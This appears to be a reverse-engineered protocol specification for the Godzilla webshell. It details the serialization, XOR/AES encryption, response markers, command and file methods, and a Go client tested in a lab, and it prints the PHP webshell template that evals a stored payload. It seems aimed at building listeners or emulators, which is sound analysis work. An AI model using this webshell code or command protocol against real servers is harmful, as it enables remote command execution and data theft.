# Godzilla v4.0.1 通信协议规范

> 本文是给「监听器 / 服务端模拟器」用的实现说明。所有结论均来自 `godzilla.jar`（v4.0.1）反编译源码，
> 标了 `[源码位置]` 的地方可直接对照。
>
> 文中靶机地址用 RFC 5737 文档地址（`192.0.2.0/24`），口令 / 密钥均为占位符。

---

## 0. 一句话模型

客户端把一组键值对按私有格式序列化成字节流 → 用 `Cryption` 加密 → 套上 `reqLeft/reqRight` → POST 给 Shell。
服务端把结果加密后塞进左右标记之间返回，客户端按标记截取并解密。

```
POST url
  body = reqLeft + Cryption.encode( Parameter.serialize(kv...) ) + reqRight

200 OK
  body = <html>...<LEFT_MARK>base64(密文)<RIGHT_MARK>...</html>
```

---

## 1. 参数序列化（最核心）

`util/http/Parameter.java` — 完全自定义的二进制格式，**不是** URL 编码，也**不是** Java 原生序列化。

```
重复 N 次，无结尾分隔符：
    key_bytes(ASCII)          ← 参数名，必须是可打印字符(0x21~0x7E)
    0x02                      ← NEXT_VALUE 分隔符
    len: int32 小端            ← value 字节长度
    value_bytes
```

`1.1 示例`

```
methodName 0x02 0A 00 00 00 "getBasicsInfo"
```

解析要点（`Parameter.unSerialize`）：
- 逐字节读，遇到 `0x02` 时前面累积的字符串就是 key；
- 遇到 `<= 0x20` 或 `> 0x7E` 的字节即认为流结束（所以 key 不能含中文/空格）；
- **没有** `0x03` 结束符 —— `NEXT_PARAMETER=3` 常量定义了但 `serialize()` 从来不发。

Python 服务端解析：

```python
def parse_params(b: bytes) -> dict:
    out, i = {}, 0
    while i < len(b):
        j = b.find(b'\x02', i)
        if j < 0: break
        key = b[i:j].decode('latin1')
        n = int.from_bytes(b[j+1:j+5], 'little')
        out[key] = b[j+5:j+5+n]
        i = j + 5 + n
    return out
```

---

## 2. 外层包裹 reqLeft / reqRight

`util/http/Http.sendHttpResponse`：若 `Cryption.isSendRLData() == true`，把 `reqLeft` / `reqRight` 拼在
**已加密的 body 前后**（默认都是空字符串）。作用是流量混淆，比如把请求伪装成 `xxx=1&` 前缀。
监听器需要能按配置剥掉前后缀，或直接忽略（默认配置下为空）。

---

## 3. PHP_XOR_BASE64（最常用）

`shells/cryptions/phpXor/PhpXor.java`

**密钥派生**

```
key_bytes = ASCII( md5(secretKey)[0:16] )     # 16 字节；secretKey = 界面里的「密钥」
```

**加密（客户端 → 服务端）**

```java
for i in 0..len-1:  data[i] ^= key[(i + 1) & 0x0F]
body = pass + "=" + URLEncode(base64(data))
```

注意下标是 `(i+1)&0xF`：第 0 字节用 `key[1]`，第 15 字节用 `key[0]`（错位一格，不是常见的 `i&0xF`）。

**响应标记**

```
findStrMd5 = md5(pass + key_string)            # key_string 即上面 16 字符
LEFT  = findStrMd5[0:16]
RIGHT = findStrMd5[16:32]
```

服务端返回 `...LEFT + base64(xor(明文结果)) + RIGHT...`，客户端 `subMiddleStr` 取中间段，base64 解码，同样 XOR 还原。

> 注意：`PHP_EVAL_XOR_BASE64` 的 key 派生略有不同（`md5(secretKey + key_string)`），且 body 形如
> `pass=<evalContent>&<secretKey>=<base64>`。

---

## 4. JAVA_AES_BASE64

`shells/cryptions/JavaAes/JavaAesBase64.java`

| 项 | 值 |
|---|---|
| 算法 | `AES` → 即 **AES/ECB/PKCS5Padding** |
| Key | `md5(secretKey)[0:16]` 的 **原始字节**（不是 hex 字符，16 字节直接作 AES-128 key） |
| IV | 无（ECB） |
| 请求 body | `pass=URLEncode(base64(aes(serialized)))` |
| 响应标记 | `md5(pass + key_string)` 前 16 / 后 16，但 **转大写** `.toUpperCase()` |

## 5. CSHAP_AES_BASE64

`shells/cryptions/cshapAes/CShapAesBase64.java`

- `AES/CBC/PKCS5Padding`，**Key 与 IV 相同**，都等于 `md5(secretKey)[0:16]` 的原始字节；
- body / 标记规则同 Java（标记大写）。

## 6. ASP_XOR_* / *_RAW 变体

- `*_RAW`：`isSendRLData()` 仍为 true，但 `encode()` 返回裸二进制（不 base64、不加 `pass=`），
  响应也是裸二进制，**没有 LEFT/RIGHT 标记**，直接整体解密。
- `ASP_*`：key 取 `md5(secretKey)[0:16]`，XOR 下标同样是 `(i+1)&0xF`，编码细节见
  `shells/cryptions/aspXor/*.java`（`AspEvalBase64` 走 eval 字符串包裹）。

---

## 7. 业务报文

加密层之下永远是 `Parameter` 序列化的键值对，`methodName` 指定服务端要执行的方法。

**首次连接 / 存活探测**（`PhpShell.getBasicsInfo`）：

```
methodName = getBasicsInfo
→ 返回文本:  FileRoot : /var/www
             CurrentDir : /var/www/html
             OsInfo : Linux ...
             CurrentUser : www-data
             ProcessArch : 64
             canCallGzipDecode : 1
             canCallGzipEncode : 1
             systempdir : /tmp
```

正则：`(FileRoot|CurrentDir|OsInfo|CurrentUser|ProcessArch|canCallGzipDecode|canCallGzipEncode|systempdir) : (.+)`

**执行命令**：`methodName=execCommand` + **`cmdLine`**（原文是命令字符串的**原始字节**，按 `encoding` 字符集编码，不是 base64；base64 只出现在 `ReqParameter.format()` 那种表单式编码里）
**文件操作**：`getFile`(dirName) / `readFileContent`(fileName) / `uploadFile`(fileName,fileValue) / `copyFile`(srcFileName,destFileName) / `moveFile` / `deleteFile`(fileName) / `newDir`(dirName) / `newFile`(fileName) / `setFileAttr`(fileName,attr) / `bigFileDownload` / `bigFileUpload`
**数据库**：`execSql`(dbType,dbHost,dbPort,dbUsername,dbPassword,execType,execSql,dbCharset,currentDb)

`getFile` 的返回格式（`\t` 分隔，首行 `ok`，第二行是当前路径）：

```
ok
/var/www/shell/
shell.php	1	2026-12-11 15:16:30	874	RW
uploads	0	2026-12-11 10:00:00	4096	RWX
```

**第 2 列 `1` 表示是文件，`0` 表示是目录**（来自 `@is_file($fullPath)?"1":"0"`，容易搞反）。

Payload 首次 `init()` 时会先 `sendHttpResponse(payload)` 把缓存 payload 推给 Shell（payload 动态更新机制），
监听器可以忽略，或记录这次「无 methodName 的请求」作为上线信号。

---

## 8. gzip

`Payload.evalFunc`：
- 请求：若服务端能力位 `canCallGzipDecode == 1`，客户端把序列化字节 **gzip 压缩后再加密**。
- 响应：若返回字节以 `1F 8B` 开头（magic `35615`），客户端先 gunzip 再当明文用。

监听器实现时：解密后先看是否 `1F 8B` → 是则 gunzip；请求侧同理先试 gunzip 再 parse。

---

## 9. 混淆开关（会影响解析）

`core/ui/component/dialog/ShellSuperRequest` + `util/http/ReqParameter`：

| 配置 | 默认 | 影响 |
|---|---|---|
| `openRandomRequestParameter` | 关 | 在 form body 里插入 1~5 个随机 `name=value` 参数 |
| `openRandomReqParameter` | 关 | 往 `Parameter` 里塞一个**随机 key** 的参数（长度 10~20），监听器必须忽略未知 key |
| `openRandomUa` | 关 | 每个请求随机 User-Agent |

→ 解析规则：**未知 methodName / 未知参数名一律忽略**，不要做白名单强校验。

---

## 10. 上线首包（已由 PHP 马模板实证）

`jar_extract/shells/cryptions/phpXor/template/base64.bin` 就是生成的 PHP 马本体，关键逻辑：

```php
function encode($D,$K){ for($i=0;$i<strlen($D);$i++){ $c=$K[$i+1&15]; $D[$i]^=$c; } return $D; }
$pass='{pass}'; $key='{secretKey}';        // {secretKey} 已被替换成 16 字符 md5 前缀
if (isset($_POST[$pass])){
    $data = encode(base64_decode($_POST[$pass]), $key);   // ← 先 base64 再 XOR
    if (isset($_SESSION['payload'])){
        $payload = encode($_SESSION['payload'], $key);
        if (strpos($payload,"getBasicsInfo")===false) $payload = encode($payload,$key);
        eval($payload);
        echo substr(md5($pass.$key),0,16);
        echo base64_encode(encode(@run($data),$key));     // ← 结果 base64(xor)
        echo substr(md5($pass.$key),16);
    } else {
        if (strpos($data,"getBasicsInfo")!==false)        // ← 首包带 payload
            $_SESSION['payload'] = encode($data,$key);
    }
}
```

由此确认：
- 首包就是「payload 代码 + getBasicsInfo handler」，服务端**存起来、不回包**（回空也接受）；
- 监听器只要在首包时回 `ok`/空串，第二个包开始按 protocol 正常应答即可；
- 每字节 XOR 的 `$K[$i+1&15]` 与服务端侧完全一致（错位一格）。

**重要**：session 过期后，同样的请求会走到 `else` 分支（`$data` 里没有 `getBasicsInfo`），
此时马**什么都不输出**——不是报错，是**空响应（连左右标记都没有）**。
所以客户端的 session 自愈判断条件应该是「解不到标记」，而不只是匹配 `not exist` 之类的文本。
（`gzl` 已按此实现：见 `engines/godzilla/client/client.go` 的 `Call`）

## 11. 监听器最小实现清单

1. 起 HTTP 服务，接收 POST；
2. 剥 `reqLeft/reqRight`；
3. 按配置的 `pass` 判断：form 体以 `pass=` 开头 → PHP 系；裸二进制 → RAW 系；
4. base64 解码 + XOR（或 AES 解密）→ 得到 `Parameter` 字节流；
5. 解析 `methodName` + 参数 → 分发；
6. 结果加密后包上 `LEFT/RIGHT` 标记（PHP 小写、Java/C# 大写）返回；
7. 首次无 `methodName` 的请求视为 payload 下发，回 `ok` 即可。

密钥三要素（建 Shell 时必须和客户端一致）：**URL、密码(pass)、密钥(secretKey)**，加密器与 Payload 类型也要对得上。

## 12. 协议已被实机验证

本规范不是纯静态分析：按它实现的 Go 客户端（本目录 `cmd/gzl` 与 `engines/godzilla`）已在真实哥斯拉马上跑通。

- 靶机：`192.0.2.10`，Ubuntu 26.04 + **PHP 8.5.4**（`php -S`）；
- 马：用 `listener -gen` 由官方 `base64.bin` 模板生成，payload.php 亦为 jar 内原件；
- 通过项：`getBasicsInfo` / `execCommand` / `getFile` / `readFileContent` / `uploadFile`
  （5000 字节随机二进制上传下载 md5 双向一致）/ GBK 输出解码 / session 丢失后自愈；
- AES 侧：`JAVA_AES_BASE64`、`CSHAP_AES_BASE64` 的密文与 JDK 参考实现（`AES`=ECB/PKCS5、
  `AES/CBC/PKCS5Padding`）逐字节相同，见 `tools/javaref/AesRef.java`。

踩过的两个坑，写协议时注意：
1. `execCommand` 的参数名是 **`cmdLine`**，不是 `cmd`；值不 base64。
2. `getFile` 返回的第 2 列 `1`=文件、`0`=目录（与直觉相反）。
